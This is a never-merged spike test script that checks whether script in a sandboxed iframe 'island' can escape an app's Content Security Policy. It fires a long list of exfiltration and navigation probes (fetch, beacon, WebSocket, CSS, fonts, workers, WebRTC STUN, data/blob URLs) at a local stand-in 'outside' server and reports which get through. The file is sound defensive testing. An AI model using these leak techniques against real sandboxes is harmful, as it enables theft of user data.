// SPIKE (custom views, never merged): can an island's script reach
// anything? A page with /app's own policy (cloud-worker/web/_headers) holds
// an island the way the plan has it: a frame with sandbox="allow-scripts"
// on a sealed page of the same origin. The island's script then tries every
// way out it can to a second server standing for the internet, and the
// note's page; this prints which got through. It also shows that a srcdoc
// frame cannot hold an island under /app's policy (its script is blocked).
//
//   ENGINE=chromium|webkit node verify-harness/spike-island.mjs
// Starts its own servers (ports 1440, 1441 and UDP 3479): no vite needed.
import { chromium, webkit } from "playwright";
import { createServer } from "node:http";
import { createSocket } from "node:dgram";
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";

const ENGINE = process.env.ENGINE ?? "chromium";
const HOME = 1440;
const OUT = 1441;
const STUN = 3479;
const OUTSIDE = `http://127.0.0.1:${OUT}`;

// /app's policy, read from where the worker serves it.
const headers = readFileSync(fileURLToPath(new URL("../cloud-worker/web/_headers", import.meta.url)), "utf8");
const APP_CSP = headers.split("\n/app\n")[1].match(/Content-Security-Policy: (.*)/)[1];

// The island page's own policy: it may run what is in it, and load or send
// nothing. `webrtc 'block'` is CSP3; an engine that does not know it says so.
const ISLAND_CSP =
  (process.env.TT ? "require-trusted-types-for 'script'; trusted-types doklin-island; " : "") +
  "sandbox allow-scripts; default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; connect-src 'none'; frame-src 'none'; child-src 'none'; worker-src 'none'; manifest-src 'none'; form-action 'none'; base-uri 'none'; webrtc 'block'";

// The loader takes WebRTC away before the island's script runs: no policy
// covers it (Chromium does not know \`webrtc 'block'\`), and a peer
// connection sends a STUN packet wherever it is told. A frame of the
// island's own, where a fresh one would be, is refused by frame-src.
const NO_RTC = process.env.KEEP_RTC ? "" : `
  ["RTCPeerConnection", "webkitRTCPeerConnection", "RTCDataChannel", "RTCRtpSender", "RTCRtpReceiver", "RTCRtpTransceiver", "RTCIceTransport", "RTCDtlsTransport", "RTCSctpTransport", "RTCSessionDescription", "RTCIceCandidate", "RTCCertificate", "RTCEncodedAudioFrame", "RTCEncodedVideoFrame", "RTCRtpScriptTransform"].forEach(function (k) {
    try { Object.defineProperty(window, k, { value: undefined, writable: false, configurable: false }); } catch (e) {}
  });`;
const LOADER = `
(function () {${NO_RTC}
  if (self.trustedTypes) try { self.__tt = trustedTypes.createPolicy("doklin-island", { createScript: function (s) { return s; } }); } catch (e) {}
  var send = function (m) { m.doklin = "island"; parent.postMessage(m, "*"); };
  addEventListener("message", function (event) {
    if (event.source !== parent) return;
    var said = event.data;
    if (!said || said.doklin !== "island" || said.type !== "start") return;
    var s = document.createElement("script");
    var text = String(said.script || "");
    s.textContent = self.trustedTypes && self.__tt ? self.__tt.createScript(text) : text;
    document.body.append(s);
  });
  send({ type: "ready" });
})();`;

const ISLAND = `<!doctype html><html><head><meta charset="utf-8"></head><body><script>${LOADER}</script></body></html>`;

const PARENT_JS = `
const params = new URLSearchParams(location.search);
const mode = params.get("mode");
const attack = params.get("attack");
window.__said = [];
const frame = document.createElement("iframe");
frame.setAttribute("sandbox", "allow-scripts");
frame.setAttribute("referrerpolicy", "no-referrer");
if (mode === "srcdoc") frame.srcdoc = ${JSON.stringify(ISLAND)};
else frame.src = "/island";
addEventListener("message", (event) => {
  if (event.source !== frame.contentWindow) return;
  const said = event.data;
  window.__said.push(said);
  if (said && said.type === "ready") frame.contentWindow.postMessage({ doklin: "island", type: "start", script: window.__attack }, "*");
});
fetch("/attack/" + attack).then((r) => r.text()).then((t) => { window.__attack = t; document.body.append(frame); });
`;

// What an island's script tries. Each reports to the page what it saw, and
// anything that reaches the outside server is logged there by name.
const PROBES = {
  // Ways out that leave the island where it is.
  quiet: `
    const said = (k, v) => parent.postMessage({ doklin: "island", type: "probe", k, v: String(v) }, "*");
    const tryIt = (k, f) => { try { const r = f(); said(k, r === undefined ? "ran" : r); } catch (e) { said(k, "threw " + e.name); } };
    said("ran", "yes");
    tryIt("parent.document", () => parent.document.title);
    tryIt("top.document", () => top.document.title);
    tryIt("localStorage", () => localStorage.length);
    tryIt("document.cookie", () => document.cookie);
    tryIt("indexedDB", () => indexedDB.open("x") && "opened");
    tryIt("origin", () => self.origin);
    tryIt("fetch", () => { fetch("${OUTSIDE}/leak/fetch?d=secret").then(() => said("fetch.done", "reached"), (e) => said("fetch.done", "failed")); });
    tryIt("fetch-no-cors", () => { fetch("${OUTSIDE}/leak/fetch-no-cors", { mode: "no-cors" }).then(() => said("fetch-no-cors.done", "reached"), () => said("fetch-no-cors.done", "failed")); });
    tryIt("xhr", () => { const x = new XMLHttpRequest(); x.open("GET", "${OUTSIDE}/leak/xhr"); x.send(); });
    tryIt("beacon", () => navigator.sendBeacon("${OUTSIDE}/leak/beacon", "secret"));
    tryIt("websocket", () => { new WebSocket("ws://127.0.0.1:${OUT}/leak/websocket"); });
    tryIt("eventsource", () => { new EventSource("${OUTSIDE}/leak/eventsource"); });
    tryIt("img", () => { const i = new Image(); i.src = "${OUTSIDE}/leak/img"; document.body.append(i); });
    tryIt("css-bg", () => { const d = document.createElement("div"); d.style.backgroundImage = "url(${OUTSIDE}/leak/css-bg)"; d.style.width = "10px"; d.style.height = "10px"; document.body.append(d); });
    tryIt("css-import", () => { const s = document.createElement("style"); s.textContent = "@import url(${OUTSIDE}/leak/css-import);"; document.head.append(s); });
    tryIt("font", () => { const f = new FontFace("x", "url(${OUTSIDE}/leak/font)"); f.load().catch(() => {}); });
    tryIt("link-stylesheet", () => { const l = document.createElement("link"); l.rel = "stylesheet"; l.href = "${OUTSIDE}/leak/link-stylesheet"; document.head.append(l); });
    tryIt("link-prefetch", () => { const l = document.createElement("link"); l.rel = "prefetch"; l.href = "${OUTSIDE}/leak/link-prefetch"; document.head.append(l); });
    tryIt("link-preload", () => { const l = document.createElement("link"); l.rel = "preload"; l.as = "image"; l.href = "${OUTSIDE}/leak/link-preload"; document.head.append(l); });
    tryIt("script-src", () => { const s = document.createElement("script"); s.src = "${OUTSIDE}/leak/script-src"; document.head.append(s); });
    tryIt("iframe", () => { const f = document.createElement("iframe"); f.src = "${OUTSIDE}/leak/iframe"; document.body.append(f); });
    tryIt("object", () => { const o = document.createElement("object"); o.data = "${OUTSIDE}/leak/object"; document.body.append(o); });
    tryIt("audio", () => { const a = new Audio("${OUTSIDE}/leak/audio"); a.load(); });
    tryIt("video-poster", () => { const v = document.createElement("video"); v.poster = "${OUTSIDE}/leak/video-poster"; document.body.append(v); });
    tryIt("worker", () => { new Worker("${OUTSIDE}/leak/worker"); });
    tryIt("worker-blob", () => { const w = new Worker(URL.createObjectURL(new Blob(["fetch('${OUTSIDE}/leak/worker-blob')"]))); });
    tryIt("svg-image", () => { document.body.insertAdjacentHTML("beforeend", '<svg><image href="${OUTSIDE}/leak/svg-image" width="5" height="5"/></svg>'); });
    tryIt("about-blank-child", () => { const f = document.createElement("iframe"); document.body.append(f); const w = f.contentWindow; w.fetch("${OUTSIDE}/leak/about-blank-child").catch(() => {}); return "made"; });
    tryIt("webrtc", () => {
      const pc = new RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${STUN}" }] });
      pc.createDataChannel("x");
      pc.createOffer().then((o) => pc.setLocalDescription(o));
      return "made";
    });
    tryIt("webrtc-child", () => {
      const f = document.createElement("iframe"); document.body.append(f);
      const P = f.contentWindow.RTCPeerConnection;
      const pc = new P({ iceServers: [{ urls: "stun:127.0.0.1:${STUN}" }] });
      pc.createDataChannel("x");
      pc.createOffer().then((o) => pc.setLocalDescription(o));
      return "made";
    });
    tryIt("webrtc-srcdoc-child", () => {
      const f = document.createElement("iframe");
      f.srcdoc = "<script>try{const pc=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${STUN}'}]});pc.createDataChannel('x');pc.createOffer().then(o=>pc.setLocalDescription(o))}catch(e){}<\/script>";
      document.body.append(f);
      return "made";
    });
    tryIt("srcdoc-attr", () => { const f = document.createElement("iframe"); f.setAttribute("srcdoc", "<script>parent.postMessage({doklin:'island',type:'probe',k:'srcdoc-attr.ran',v:'yes'},'*')<\/script>"); document.body.append(f); return "made"; });
    tryIt("srcdoc-innerHTML", () => { const d = document.createElement("div"); d.innerHTML = "<iframe srcdoc=\\"<script>parent.postMessage({doklin:'island',type:'probe',k:'srcdoc-innerHTML.ran',v:'yes'},'*')<\/script>\\"></iframe>"; document.body.append(d); return "made"; });
    tryIt("javascript-url", () => { const f = document.createElement("iframe"); f.src = "javascript:parent.postMessage({doklin:'island',type:'probe',k:'javascript-url.ran',v:'yes'},'*')"; document.body.append(f); return "made"; });
    tryIt("popup", () => (window.open("${OUTSIDE}/leak/popup") ? "opened" : "refused"));
    tryIt("dns-prefetch", () => { const l = document.createElement("link"); l.rel = "dns-prefetch"; l.href = "//leak-dns-prefetch.invalid"; document.head.append(l); });
  `,
  // Ways out that take the island away: one each.
  "nav-self": `location.href = "${OUTSIDE}/leak/nav-self";`,
  "nav-link": `const a = document.createElement("a"); a.href = "${OUTSIDE}/leak/nav-link"; document.body.append(a); a.click();`,
  "nav-link-top": `const a = document.createElement("a"); a.href = "${OUTSIDE}/leak/nav-link-top"; a.target = "_top"; document.body.append(a); a.click();`,
  "nav-link-blank": `const a = document.createElement("a"); a.href = "${OUTSIDE}/leak/nav-link-blank"; a.target = "_blank"; document.body.append(a); a.click();`,
  "nav-meta": `const m = document.createElement("meta"); m.httpEquiv = "refresh"; m.content = "0;url=${OUTSIDE}/leak/nav-meta"; document.head.append(m);`,
  "nav-form": `const f = document.createElement("form"); f.action = "${OUTSIDE}/leak/nav-form"; f.method = "GET"; document.body.append(f); f.submit();`,
  "nav-top": `try { top.location = "${OUTSIDE}/leak/nav-top"; } catch (e) {}`,
  "nav-parent": `try { parent.location = "${OUTSIDE}/leak/nav-parent"; } catch (e) {}`,
  "nav-data": `location.href = "data:text/html,<script>fetch('${OUTSIDE}/leak/nav-data')<\\/script>";`,
  "nav-blob": `location.href = URL.createObjectURL(new Blob(["<script>fetch('${OUTSIDE}/leak/nav-blob')<\\/script>"], { type: "text/html" }));`,
};

const leaks = [];
const outside = createServer((req, res) => {
  leaks.push(req.url.split("?")[0].replace("/leak/", ""));
  res.writeHead(200, { "Access-Control-Allow-Origin": "*", "Content-Type": "text/plain" });
  res.end("x");
});
outside.on("upgrade", (req, socket) => {
  leaks.push(req.url.replace("/leak/", ""));
  socket.destroy();
});
await new Promise((r) => outside.listen(OUT, "127.0.0.1", r));
const stun = createSocket("udp4");
stun.on("message", () => leaks.push("webrtc (a STUN packet)"));
await new Promise((r) => stun.bind(STUN, "127.0.0.1", r));

const home = createServer((req, res) => {
  const url = new URL(req.url, `http://127.0.0.1:${HOME}`);
  if (url.pathname === "/app") {
    // PARENT_CSP=none stands for the Mac app (Tauri's csp is null) and the
    // iPhone's editor page, which have no policy of their own.
    res.writeHead(200, { "Content-Type": "text/html", ...(process.env.PARENT_CSP === "none" ? {} : { "Content-Security-Policy": APP_CSP }) });
    res.end(`<!doctype html><html><head><meta charset="utf-8"><title>Note</title></head><body><p>The note.</p><script src="/parent.js"></script></body></html>`);
  } else if (url.pathname === "/parent.js") {
    res.writeHead(200, { "Content-Type": "text/javascript" });
    res.end(PARENT_JS);
  } else if (url.pathname === "/island") {
    res.writeHead(200, { "Content-Type": "text/html; charset=utf-8", "Content-Security-Policy": ISLAND_CSP, "Referrer-Policy": "no-referrer" });
    res.end(ISLAND);
  } else if (url.pathname.startsWith("/attack/")) {
    res.writeHead(200, { "Content-Type": "text/plain" });
    res.end(PROBES[url.pathname.slice(8)] ?? "");
  } else {
    res.writeHead(404);
    res.end();
  }
});
await new Promise((r) => home.listen(HOME, "127.0.0.1", r));

const browser = await (ENGINE === "webkit" ? webkit : chromium).launch();
const context = await browser.newContext();
const consoleLines = [];
const lines = [];
const popups = [];

async function run(mode, attack) {
  const page = await context.newPage();
  page.on("popup", (p) => popups.push(p.url() || "a window"));
  page.on("console", (m) => consoleLines.push(`${mode}/${attack}: ${m.text()}`));
  page.on("pageerror", (e) => consoleLines.push(`${mode}/${attack}: pageerror ${e.message}`));
  await page.goto(`http://127.0.0.1:${HOME}/app?mode=${mode}&attack=${attack}`);
  await page.waitForTimeout(2500);
  const said = await page.evaluate(() => window.__said);
  const topUrl = page.url();
  await page.close();
  return { said, topUrl };
}

// srcdoc: the island inherits /app's policy, so its loader never runs.
const srcdoc = await run("srcdoc", "quiet");
lines.push(`srcdoc island under /app's policy: ${srcdoc.said.some((s) => s && s.type === "ready") ? "RUNS" : "its script is blocked (as expected)"}`);

// The sealed page.
const before = leaks.length;
const quiet = await run("page", "quiet");
const seen = Object.fromEntries(quiet.said.filter((s) => s && s.type === "probe").map((s) => [s.k, s.v]));
lines.push(`sealed island runs: ${seen.ran === "yes" ? "yes" : "NO"}`);
for (const k of ["parent.document", "top.document", "localStorage", "document.cookie", "indexedDB", "origin", "popup", "webrtc", "webrtc-child", "webrtc-srcdoc-child", "about-blank-child", "srcdoc-attr", "srcdoc-attr.ran", "srcdoc-innerHTML", "srcdoc-innerHTML.ran", "javascript-url", "javascript-url.ran"]) lines.push(`  ${k}: ${seen[k]}`);
const quietLeaks = leaks.slice(before);
for (const navigation of Object.keys(PROBES).filter((k) => k.startsWith("nav-"))) {
  const was = leaks.length;
  const r = await run("page", navigation);
  const got = leaks.slice(was);
  lines.push(`${navigation}: ${got.length ? `REACHED the outside (${got.join(", ")})` : "stayed in"}${r.topUrl.includes(`:${HOME}/app`) ? "" : `, the page went to ${r.topUrl}`}`);
}
lines.push(`quiet ways out that REACHED the outside: ${quietLeaks.length ? [...new Set(quietLeaks)].join(", ") : "none"}`);
lines.push(`windows the island opened: ${popups.join(", ") || "none"}`);

console.log(`spike-island (${ENGINE}${process.env.PARENT_CSP === "none" ? ", a page with no policy" : ""}${process.env.TT ? ", Trusted Types" : ""}${process.env.KEEP_RTC ? ", WebRTC kept" : ""})`);
console.log(lines.join("\n"));
const notes = consoleLines.filter((l) => /webrtc|Unrecognized|directive|Error/i.test(l) && !/violates the following/.test(l));
if (notes.length) console.log("ENGINE NOTES\n  " + [...new Set(notes)].slice(0, 6).join("\n  "));
await browser.close();
outside.close();
home.close();
stun.close();
